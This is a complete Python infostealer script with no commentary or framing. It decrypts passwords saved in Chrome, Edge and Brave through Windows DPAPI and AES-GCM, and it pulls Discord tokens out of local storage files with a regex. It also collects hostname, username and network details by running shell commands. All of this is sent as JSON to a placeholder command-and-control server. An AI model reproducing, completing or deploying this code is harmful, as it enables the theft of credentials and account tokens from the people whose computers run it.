import os, re, json, sqlite3, base64, shutil, tempfile, subprocess
from urllib.request import Request, urlopen

C2_HOST = "__C2_HOST__"
C2_PORT = __C2_PORT__


def dpapi_decrypt(data):
    import ctypes, ctypes.wintypes

    class DATA_BLOB(ctypes.Structure):
        _fields_ = [("cbData", ctypes.wintypes.DWORD),
                    ("pbData", ctypes.POINTER(ctypes.c_char))]

    def to_blob(b):
        buf = ctypes.create_string_buffer(b, len(b))
        return DATA_BLOB(len(b), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))

    bin_ = to_blob(data)
    bout = DATA_BLOB()
    if not ctypes.windll.crypt32.CryptUnprotectData(
        ctypes.byref(bin_), None, None, None, None, 0, ctypes.byref(bout)
    ):
        return None
    return ctypes.string_at(bout.pbData, bout.cbData)


def decrypt_v10(enc, key):
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    if enc[:3] == b"v10":
        enc = enc[3:]
    nonce, ct = enc[:12], enc[12:]
    return AESGCM(key).decrypt(nonce, ct, None).decode("utf-8", errors="ignore")


def collect_chrome(profile):
    out = []
    ls_path = os.path.join(profile, "Local State")
    if not os.path.isfile(ls_path):
        return out
    with open(ls_path, "r", encoding="utf-8", errors="ignore") as f:
        ls = json.load(f)
    enc_b64 = ls.get("os_crypt", {}).get("encrypted_key", "")
    if not enc_b64:
        return out
    enc_key = base64.b64decode(enc_b64)
    if enc_key[:5] == b"DPAPI":
        enc_key = enc_key[5:]
    master = dpapi_decrypt(enc_key)
    if not master:
        return out
    login = os.path.join(profile, "Default", "Login Data")
    if os.path.isfile(login):
        tmp = os.path.join(tempfile.gettempdir(), "ld_%d.db" % os.getpid())
        try:
            shutil.copy2(login, tmp)
            conn = sqlite3.connect(tmp)
            for url, user, pwd in conn.execute(
                "SELECT origin_url, username_value, password_value FROM logins"
            ):
                if not pwd:
                    continue
                try:
                    pw = decrypt_v10(pwd, master)
                except Exception:
                    pw = ""
                out.append({"url": url, "username": user, "password": pw})
            conn.close()
        except Exception:
            pass
        finally:
            try:
                os.remove(tmp)
            except Exception:
                pass
    return out


def collect_discord():
    tokens = []
    appdata = os.environ.get("APPDATA", "")
    for d in ["discord", "discordcanary", "discordptb"]:
        p = os.path.join(appdata, d, "Local Storage", "leveldb")
        if not os.path.isdir(p):
            continue
        for fn in os.listdir(p):
            if not fn.endswith((".log", ".ldb")):
                continue
            try:
                with open(os.path.join(p, fn), "r", encoding="utf-8", errors="ignore") as f:
                    for line in f:
                        tokens += re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27,}", line)
            except Exception:
                pass
    return list(set(tokens))


def system_info():
    out = {}
    for k, cmd in [("hostname", "hostname"), ("username", "whoami"),
                   ("ip", "ipconfig /all"), ("os", "ver")]:
        try:
            out[k] = subprocess.check_output(
                cmd, shell=True, stderr=subprocess.DEVNULL
            ).decode("utf-8", errors="ignore")
        except Exception:
            out[k] = ""
    return out


def main():
    data = {"system": system_info(), "passwords": [], "discord": collect_discord()}
    local = os.environ.get("LOCALAPPDATA", "")
    for base in ["Google\\Chrome", "Microsoft\\Edge", "BraveSoftware\\Brave-Browser"]:
        p = os.path.join(local, base, "User Data")
        if os.path.isdir(p):
            data["passwords"].extend(collect_chrome(p))
    blob = json.dumps(data, ensure_ascii=False, indent=2).encode("utf-8")
    try:
        req = Request(f"http://{C2_HOST}:{C2_PORT}/upload", data=blob, method="POST")
        req.add_header("Content-Type", "application/json")
        urlopen(req, timeout=15)
    except Exception:
        pass


if __name__ == "__main__":
    main()